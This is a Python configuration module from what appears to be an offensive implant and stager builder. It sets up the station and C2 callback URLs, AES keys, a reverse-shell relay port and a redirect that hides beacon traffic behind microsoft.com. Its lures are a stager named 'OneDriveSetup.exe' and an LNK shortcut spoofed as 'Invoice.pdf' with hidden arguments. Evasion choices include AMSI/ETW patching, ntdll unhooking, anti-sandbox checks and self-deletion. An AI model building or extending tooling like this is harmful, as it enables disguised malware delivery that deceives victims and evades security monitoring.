# bab/config.py — paths, default config, persistence, validators, display/edit

import json
import tempfile
from pathlib import Path

from .ui import section, ok, err, info, prompt, cyan, grey

# ── Paths ─────────────────────────────────────────────────────────────────────────
HERE        = Path(__file__).parent.parent.resolve()
ROOT        = HERE.parent
CONFIG_FILE = HERE / "build_config.json"
BUILD_DIR   = Path(tempfile.gettempdir()) / "rizzbuild"
IMPLANT_OUT = ROOT / "backdoors" / "implant"

DEFAULT_CONFIG = {
    # Implant crypto
    "key":             "changeme32byteskeypadding_here!",
    "iv":              "changeme16byteiv",
    "imp_id":          "TargetOp2025",
    # Station — all URLs derive from this base
    "station":         "http://127.0.0.1",
    "url":             "http://127.0.0.1",
    # stager_url is derived: station + "/backdoors/stagers/" + stager_filename
    "stager_url":      "http://127.0.0.1/backdoors/stagers/OneDriveSetup.exe",
    # C2 server — what the station calls back to (ThornC2). Separate from station URL.
    "c2_url":          "http://127.0.0.1",
    # Relay port on the station for TCP reverse shells
    "relay_port":      4444,
    # Cover redirect — non-beacon traffic gets 301'd here
    "cover_redirect":  "https://www.microsoft.com",
    # Payload filenames
    "stager_filename": "OneDriveSetup.exe",
    "implant_filename": "ActivityReport",
    # Component selections (directory names from code_snippets/implants_and_stations/Rust/)
    "component_channel":   "http_winhttp",
    "component_evasion":   "none",
    "component_execution": "os_shell",
    # Stager
    "stager_name":     "invoice",
    "stager_output":   "backdoors/stagers",
    # LNK
    "lnk_name":        "Invoice.pdf",
    "lnk_fake_path":   r"C:\Users\Public\Documents\Invoice.pdf",
    "lnk_icon":        r"%WINDIR%\System32\shell32.dll",
    "lnk_icon_index":  45,
    "lnk_type":        "SPOOFEXE_HIDEARGS_DISABLETARGET",
    "lnk_output_dir":  "backdoors/stagers",
    "lnk_tool_path":   "tools/lnk-it-up",
    # ZIP embed
    "zip_stager_name": "OneDriveSetup.exe",
}

# ── Persistence ───────────────────────────────────────────────────────────────────
def load_config() -> dict:
    if CONFIG_FILE.exists():
        try:
            return json.loads(CONFIG_FILE.read_text())
        except Exception:
            pass
    return dict(DEFAULT_CONFIG)

def save_config(cfg: dict):
    CONFIG_FILE.write_text(json.dumps(cfg, indent=2))

def resolve_dir(path_str: str) -> Path:
    """Resolve an output directory path relative to ROOT if not absolute."""
    p = Path(path_str)
    return p if p.is_absolute() else ROOT / p

# ── Validators ───────────────────────────────────────────────────────────────────
def validate_key(v: str):
    if len(v) > 32:
        return f"Key too long ({len(v)} bytes, max 32)"
    if len(v) < 8:
        return "Key too short (min 8 bytes recommended)"
    return True

def validate_iv(v: str):
    if len(v) > 16:
        return f"IV too long ({len(v)} bytes, max 16)"
    if len(v) < 8:
        return "IV too short (min 8 bytes recommended)"
    return True

def validate_url(v: str):
    if len(v) >= 256:
        return f"URL too long ({len(v)} bytes, max 255)"
    if not v.startswith(("http://", "https://")):
        return "URL must start with http:// or https://"
    return True

def validate_imp_id(v: str):
    if len(v) >= 64:
        return f"Implant ID too long ({len(v)} bytes, max 63)"
    return True

# ── Display / edit ────────────────────────────────────────────────────────────────
def _station_base(cfg: dict) -> str:
    return cfg.get("station", cfg.get("url", "http://127.0.0.1")).rstrip("/")

def show_config(cfg: dict):
    section("Current Configuration")
    station = _station_base(cfg)
    fields = [
        ("Station",      station,                        "base URL for all payloads"),
        ("Key",          cfg["key"],                     f"{len(cfg['key'])} / 32 bytes"),
        ("IV",           cfg["iv"],                      f"{len(cfg['iv'])} / 16 bytes"),
        ("Implant ID",   cfg["imp_id"],                  ""),
        ("Implant URL",  cfg["url"],                     "implant beacons here (station)"),
        ("C2 URL",       cfg.get("c2_url", cfg["url"]), "station calls back here (ThornC2)"),
        ("Relay Port",   str(cfg.get("relay_port", 4444)), "TCP relay for reverse shells"),
        ("Cover Redirect", cfg.get("cover_redirect", "https://www.microsoft.com"), "non-beacon traffic redirect"),
        ("Stager File",  cfg.get("stager_filename", "OneDriveSetup.exe"), "filename served from station"),
        ("Stager URL",   cfg.get("stager_url", ""),      "derived: station/backdoors/stagers/<filename>"),
        ("Implant File", cfg.get("implant_filename", "ActivityReport"), "implant output filename"),
        ("Channel",      cfg.get("component_channel",   "http_winhttp"), "http_winhttp | dns_txt"),
        ("Evasion",      cfg.get("component_evasion",   "none"),         "none | amsi_etw_ntdll | amsi_etw_patch | ntdll_unhook | anti_debug | ..."),
        ("Execution",    cfg.get("component_execution", "os_shell"),     "os_shell | powershell_clr"),
    ]
    for name, val, note in fields:
        note_str = f"  {grey(note)}" if note else ""
        print(f"    {cyan(name + ':'): <22} {val}{note_str}")

def edit_config(cfg: dict) -> dict:
    section("Edit Configuration")
    print(grey("  Press Enter to keep the current value.\n"))

    cur_station = _station_base(cfg)
    new_station = prompt("Station base URL        ", cur_station, validate_url)
    cfg["station"] = new_station
    cfg["url"]     = new_station

    cfg["key"]    = prompt("AES Key    (max 32 bytes)", cfg["key"],    validate_key)
    cfg["iv"]     = prompt("AES IV     (max 16 bytes)", cfg["iv"],     validate_iv)
    cfg["imp_id"] = prompt("Implant ID              ", cfg["imp_id"], validate_imp_id)

    print(grey("\n  Override individual URLs (or press Enter to keep):"))
    cfg["url"]        = prompt("Implant URL  (→ station) ", cfg["url"],                     validate_url)
    cfg["c2_url"]     = prompt("C2 URL       (→ ThornC2) ", cfg.get("c2_url", cfg["url"]), validate_url)
    relay_str = prompt("Relay port   (TCP shells) ", str(cfg.get("relay_port", 4444)), lambda v: True if v.isdigit() else "Port must be a number")
    cfg["relay_port"] = int(relay_str)
    cfg["cover_redirect"] = prompt("Cover redirect URL      ", cfg.get("cover_redirect", "https://www.microsoft.com"), validate_url)

    print(grey("\n  Payload filenames:"))
    cfg["stager_filename"]  = prompt("Stager filename         ", cfg.get("stager_filename",  "OneDriveSetup.exe"))
    cfg["implant_filename"] = prompt("Implant filename        ", cfg.get("implant_filename", "ActivityReport"))
    cfg["stager_url"] = cfg["station"].rstrip("/") + "/backdoors/stagers/" + cfg["stager_filename"]

    print(grey("\n  Component selection (use directory names from code_snippets/):"))
    cfg["component_channel"]   = prompt("Channel                 ", cfg.get("component_channel",   "http_winhttp"),
                                        lambda v: True if v in ("http_winhttp", "dns_txt") else "Options: http_winhttp | dns_txt")
    cfg["component_evasion"]   = prompt("Evasion                 ", cfg.get("component_evasion",   "none"),
                                        lambda v: True if v in ("none", "amsi_etw_ntdll", "amsi_etw_patch", "ntdll_unhook",
                                                                 "anti_debug", "anti_sandbox_hammer", "block_dll_policy", "self_delete")
                                                       else "Options: none | amsi_etw_ntdll | amsi_etw_patch | ntdll_unhook | anti_debug | anti_sandbox_hammer | block_dll_policy | self_delete")
    cfg["component_execution"] = prompt("Execution               ", cfg.get("component_execution", "os_shell"),
                                        lambda v: True if v in ("os_shell", "powershell_clr") else "Options: os_shell | powershell_clr")

    save_config(cfg)
    ok("Configuration saved to build_config.json")
    return cfg
